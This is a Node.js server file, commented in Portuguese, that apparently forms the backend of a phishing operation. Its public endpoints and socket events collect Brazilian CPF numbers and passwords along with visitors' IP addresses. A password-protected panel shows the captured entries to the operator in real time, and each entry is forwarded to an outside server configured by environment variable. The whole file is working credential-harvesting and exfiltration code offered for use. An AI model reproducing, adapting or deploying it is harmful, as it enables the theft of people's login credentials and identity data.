const path = require('path');
const http = require('http');
const express = require('express');
const { Server } = require('socket.io');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.set('trust proxy', true);
app.use(express.json({ limit: '32kb' }));
app.use(express.urlencoded({ extended: true, limit: '32kb' }));

const PUBLIC = path.join(__dirname, 'public');

/* ---------- credenciais ---------- */
const USER = process.env.PAINEL_USER || 'admin';
const PASS = process.env.PAINEL_PASS || 'troque-esta-senha';
const confere = (u, p) => typeof p === 'string' && u === USER && p === PASS;

function credenciais(header) {
  const [tipo, cred] = (header || '').split(' ');
  if (tipo !== 'Basic' || !cred) return null;
  const [u, ...resto] = Buffer.from(cred, 'base64').toString('utf8').split(':');
  return { u, p: resto.join(':') };   // senha pode conter ":"
}

function auth(req, res, next) {
  const c = credenciais(req.headers.authorization);
  if (c && confere(c.u, c.p)) return next();
  res.set('WWW-Authenticate', 'Basic realm="painel"').status(401).send('Acesso restrito');
}

// auth ANTES do static, senão o arquivo do painel vaza
app.use('/painel', auth);
app.use('/painel.html', auth);
app.use('/api', auth);
app.use(express.static(PUBLIC, { extensions: ['html'] }));

/* ---------- armazenamento ---------- */
const registros = [];
const MAX = 500;

function registrar(pacote, ip) {
  if (registros.some(r => r.horario && r.horario === pacote.horario)) return null;

  const item = {
    id: Math.random().toString(36).slice(2, 10),
    acao: String(pacote.acao || 'login').slice(0, 40),
    etapa: Number(pacote.etapa) || 1,
    cpf: String(pacote.cpf || '').slice(0, 20),
    senha: pacote.senha ? String(pacote.senha).slice(0, 120) : null,
    horario: pacote.horario ? String(pacote.horario).slice(0, 40) : null,
    ip,
    recebidoEm: new Date().toISOString()
  };

  registros.unshift(item);
  if (registros.length > MAX) registros.pop();
  io.emit('novo', item);            // só o index escuta aqui
  painel.emit('novo', item);        // painel autenticado
  repassar(item);
  return item;
}

/* ---------- repasse ---------- */
const DESTINO = process.env.DESTINO_URL;
const TOKEN = process.env.DESTINO_TOKEN;

async function repassar(item) {
  if (!DESTINO) return;
  try {
    const r = await fetch(DESTINO, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        ...(TOKEN ? { Authorization: 'Bearer ' + TOKEN } : {})
      },
      body: JSON.stringify(item),
      signal: AbortSignal.timeout(8000)
    });
    console.log('repasse', r.status, item.id);
  } catch (e) {
    console.warn('falha no repasse', item.id, e.message);
  }
}

/* ---------- captura (pública) ---------- */
function capturar(pacote, ip) {
  if (!pacote || !pacote.cpf) return { ok: false, status: 400 };
  const item = registrar(pacote, ip);
  return { ok: true, status: 200, duplicado: !item };
}

app.post('/dados', (req, res) => {
  const r = capturar(req.body, req.ip);
  res.status(r.status).json(r);
});

app.get('/dados', (req, res) => {
  const r = capturar(req.query, req.ip);
  res.status(r.status).json(r);
});

/* ---------- painel ---------- */
app.get('/painel', (req, res) => {
  res.sendFile(path.join(PUBLIC, 'painel.html'));
});

app.get('/api/registros', (req, res) => res.json(registros));
app.post('/api/limpar', (req, res) => {
  registros.length = 0;
  io.emit('limpar');
  painel.emit('limpar');
  res.json({ ok: true });
});

/* ---------- socket público (só envia) ---------- */
io.on('connection', s => {
  s.on('dados', p => { if (p && p.cpf) registrar(p, s.handshake.address); });
  s.on('mensagem', m => console.log('mensagem', String(m).slice(0, 200)));
});

/* ---------- socket do painel (autenticado) ---------- */
const painel = io.of('/painel');

painel.use((socket, next) => {
  const a = socket.handshake.auth || {};
  if (confere(a.user, a.pass)) return next();

  const c = credenciais(socket.handshake.headers.authorization);
  if (c && confere(c.u, c.p)) return next();

  next(new Error('nao autorizado'));
});

painel.on('connection', s => s.emit('historico', registros));

server.listen(process.env.PORT || 3000, () => console.log('no ar'));
